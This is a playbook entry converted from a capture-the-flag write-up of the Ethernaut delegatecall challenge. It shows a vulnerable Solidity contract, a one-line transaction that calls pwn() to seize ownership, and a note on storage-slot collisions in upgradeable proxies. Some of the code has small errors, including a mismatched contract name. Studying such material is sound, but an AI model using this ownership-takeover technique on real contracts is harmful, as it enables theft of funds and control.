---
id: challenge-solidity-delegatecall-attack-17d525
name: solidity delegatecall Attack
description: Reference: https://github.com/Macmod/ethernaut-writeups/blob/master/4-delegation.md
category: pwn
triggers: [solidity delegatecall attack, general, unknown, solidity, delegatecall, attack]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-e366c6b8e9dc
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solidity delegatecall Attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-e366c6b8e9dc.json` (`TECH-D57DA95047A2400B`)
**Source validation:** `imported`

## When to use

- solidity delegatecall Attack
- general
- Unknown

## Steps

### 1. 1. Vulnerable Contract

Below is the example contracts from Ethernaut. That uses delegatecall method in the fallback() function.

```bash
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract DelegateA {
  address public owner;

  constructor(address _owner) {
    owner = _owner;
  }

  function pwn() public {
    owner = msg.sender;
  }
}

contract DelegateB {
    address public owner;
    DelegateA delegateA;

    constructor(address _delegateA) {
        delegateA = Delegate(_delegateA);
        owner = msg.sender;
    }

    fallback() external {
        (bool result,) = address(delegateA).delegatecall(msg.data);
        if (result) {
            this;
        }
    }
}
```

### 2. 2. Attack

Call the pwn function by sending transaction because delegatecall exists in fallback function. This changes the owner of the DelegateA contract to msg.sender because the delegatecall overrides the slot value in the callee contract (it's DelegateA). In short, we can become the owner of this contract.

```bash
contract.sendTransaction({data: web3.sha3('pwn()').slice(0, 10)})
```

### 3. Upgradeable Contract Storage Overriding

If the contract is upgradeable using Proxy contract and the slot order is difference, we may be able to manipulate arbitrary slot values with delegatecall.

```bash
contract ExampleV1 {
	uint public balance; // <- we can overwrite this from the ExampleV2 contract
}

contract ExampleV2 {
	address public owner; // <- we can overwrite this from the ExampleV1 contract
}
```

## Placeholders to review

`SPDX`, `MIT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
